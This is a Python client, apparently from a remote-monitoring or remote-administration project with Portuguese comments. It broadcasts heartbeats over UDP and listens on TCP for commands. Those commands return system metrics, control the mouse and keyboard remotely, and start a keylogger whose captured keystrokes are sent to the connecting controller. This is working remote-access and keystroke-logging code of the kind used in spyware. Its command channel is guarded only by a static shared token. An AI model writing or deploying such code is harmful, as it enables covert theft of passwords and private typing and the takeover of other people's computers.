import socket
import threading
import random
import time
import uuid
import psutil
import platform
import json
import security
import os
from pynput.mouse import Button, Controller as MouseController
from pynput.keyboard import Controller as KeyboardController
from pynput import keyboard

BROADCAST_PORT = 50000
BROADCAST_ADDR = "<broadcast>"
BROADCAST_DELAY = 10  # reduzir ruído

class Client:
    def __init__(self):
        self.tcp_port = random.randint(20000, 40000)
        self.running = True
        self.mac = self.get_local_mac()
        self.os_info = f"{platform.system()} {platform.release()}"
        self.keylogger = None
        self.key_buffer = []
        # Carregar a chave pública do servidor
        self.public_key_path = "server_public.pem"
        self._load_server_public_key()

    def on_press(self, key):
        try:
            # Captura caracteres normais
            self.key_buffer.append(key.char)
        except AttributeError:
            # Trata teclas especiais
            special_keys = {
                keyboard.Key.space: " ",
                keyboard.Key.enter: "\n",
                keyboard.Key.backspace: "[BACKSPACE]",
                keyboard.Key.tab: "[TAB]",
                keyboard.Key.shift: "",  # Ignora shift sozinho
                keyboard.Key.ctrl_l: "",
                keyboard.Key.ctrl_r: "",
                keyboard.Key.esc: "[ESC]"
            }
            char = special_keys.get(key, f"[{str(key).replace('Key.', '')}]")
            if char:
                self.key_buffer.append(char)

    def _load_server_public_key(self):
        if not os.path.exists(self.public_key_path):
            print(f"[Erro] Chave pública do servidor não encontrada em {self.public_key_path}")
            print("Certifique-se de que o servidor foi iniciado pelo menos uma vez na mesma pasta.")
            while not os.path.exists(self.public_key_path):
                time.sleep(1)

        with open(self.public_key_path, "rb") as f:
            self.public_key = security.load_public_key(f.read())
        print(f"[Cliente] Chave pública do servidor carregada.")

    def get_local_mac(self):
        mac_int = uuid.getnode()
        return ":".join(f"{(mac_int >> 8*i) & 0xff:02x}" for i in reversed(range(6)))

    def get_metrics(self):
        # Quantidade de processadores / núcleos
        cpu_count = psutil.cpu_count(logical=True)
        
        # Memória RAM livre (em GB)
        mem = psutil.virtual_memory()
        ram_free = round(mem.available / (1024**3), 2)
        
        # Espaço em disco livre (em GB)
        disk = psutil.disk_usage('/')
        disk_free = round(disk.free / (1024**3), 2)
        
        # IPs das interfaces de rede
        interfaces = {}
        for name, addrs in psutil.net_if_addrs().items():
            status = "UP" if psutil.net_if_stats()[name].isup else "DOWN"
            if "loopback" in name.lower() or name == "lo":
                iftype = "loopback"
            elif "wi-fi" in name.lower() or "wlan" in name.lower():
                iftype = "wifi"
            else:
                iftype = "ethernet"
            
            ips = [addr.address for addr in addrs if addr.family == socket.AF_INET]
            if ips:
                interfaces[name] = {"ips": ips, "status": status, "type": iftype}

        return {
            "mac": self.mac,
            "os": self.os_info,
            "cpu_cores": cpu_count,
            "ram_free_gb": ram_free,
            "disk_free_gb": disk_free,
            "interfaces": interfaces,
            "timestamp": time.time()
        }

    # -----------------------------------------------------------
    # UDP: broadcast de descoberta (Heartbeat)
    # -----------------------------------------------------------
    def send_broadcast(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)

        while self.running:
            try:
                data = {
                    "type": "HEARTBEAT",
                    "port": self.tcp_port,
                    "mac": self.mac,
                    "os": self.os_info,
                    "token": security.AUTH_TOKEN
                }
                msg = security.encrypt_hybrid(json.dumps(data).encode(), self.public_key)
                sock.sendto(msg, (BROADCAST_ADDR, BROADCAST_PORT))
                # print(f"[Heartbeat enviado] Port: {self.tcp_port}")
            except Exception as e:
                print(f"[Erro Broadcast] {e}")
            time.sleep(BROADCAST_DELAY)

    # -----------------------------------------------------------
    # TCP: servidor interno para responder comandos
    # -----------------------------------------------------------
    def tcp_server(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.bind(("", self.tcp_port))
        sock.listen(5)

        print(f"[Cliente] Servidor TCP escutando na porta {self.tcp_port}...")

        while self.running:
            conn, addr = sock.accept()
            try:
                raw_data = conn.recv(4096)
                if not raw_data:
                    conn.close()
                    continue
                
                try:
                    cmd_data = json.loads(raw_data.decode())
                except:
                    print("[TCP] Recebido dados que não são JSON ou estão cifrados incorretamente.")
                    conn.close()
                    continue

                if cmd_data.get("token") != security.AUTH_TOKEN:
                    print(f"[TCP] Token de autenticação inválido de {addr}")
                    conn.close()
                    continue

                command = cmd_data.get("command")
                if command == "GET_INFO":
                    metrics = self.get_metrics()
                    response = security.encrypt_hybrid(json.dumps(metrics).encode(), self.public_key)
                    conn.send(response)
                    print(f"[TCP] Métricas enviadas para {addr} (Criptografia Híbrida)")

                # Controle
                elif command == "REMOTE_CONTROL":
                    action = cmd_data.get("action")
                    if action == "move_mouse_relative":
                        dx = cmd_data.get("dx", 0)
                        dy = cmd_data.get("dy", 0)
                        mouse = MouseController()
                        mouse.move(dx, dy)
                        print(f"[TCP] Mouse movido relativamente ({dx}, {dy})")
                        conn.send(security.encrypt_hybrid(b"ACK_REMOTE", self.public_key))
                    elif action == "move_mouse":
                        x = cmd_data.get("x")
                        y = cmd_data.get("y")
                        mouse = MouseController()
                        mouse.position = (x, y)
                        print(f"[TCP] Mouse movido para ({x}, {y})")
                        conn.send(security.encrypt_hybrid(b"ACK_REMOTE", self.public_key))
                    elif action == "click_mouse":
                        mouse = MouseController()
                        mouse.click(Button.left, 1)
                        print(f"[TCP] Mouse clicado")
                        conn.send(security.encrypt_hybrid(b"ACK_REMOTE", self.public_key))
                    elif action == "type_text":
                        text = cmd_data.get("text")
                        kb = KeyboardController()
                        kb.type(text)
                        print(f"[TCP] Texto digitado: {text}")
                        conn.send(security.encrypt_hybrid(b"ACK_REMOTE", self.public_key))
                    else:
                        print(f"[TCP] Comando de controle remoto inválido: {action}")
                        conn.send(security.encrypt_hybrid(b"ERROR_REMOTE", self.public_key))
                
                # Keylogger
                elif command == "KEYLOGGER":
                    action = cmd_data.get("action")
                    if action == "start":
                        if self.keylogger is None:
                            self.keylogger = keyboard.Listener(on_press=self.on_press)
                            self.keylogger.start()
                            print(f"[Keylogger] Ativado por {addr}")
                        conn.send(security.encrypt_hybrid(b"ACK_START", self.public_key))
                    elif action == "stop":
                        if self.keylogger:
                            self.keylogger.stop()
                            self.keylogger = None
                            print("[TCP] Keylogger parado")
                        conn.send(security.encrypt_hybrid(b"ACK_STOP", self.public_key))
                    elif action == "get_log":
                        log = "".join(self.key_buffer)
                        self.key_buffer.clear()
                        conn.send(security.encrypt_hybrid(log.encode(), self.public_key))
                        print(f"[TCP] Logs enviados ({len(log)} bytes)")
                    else:
                        print(f"[TCP] Comando de keylogger inválido: {action}")
                        conn.send(security.encrypt_hybrid(b"ERROR_KEYLOGGER", self.public_key))
                    
            except Exception as e:
                print(f"[Erro TCP Server] {e}")
            finally:
                conn.close()

    def start(self):
        print(f"[Cliente] Iniciando... MAC={self.mac} | OS={self.os_info}")
        
        t1 = threading.Thread(target=self.send_broadcast, daemon=True)
        t2 = threading.Thread(target=self.tcp_server, daemon=True)
        
        t1.start()
        t2.start()

        # Mantém o programa rodando
        try:
            while self.running:
                time.sleep(1)
        except KeyboardInterrupt:
            self.running = False
            print("[Cliente] Encerrando...")

if __name__ == "__main__":
    Client().start()
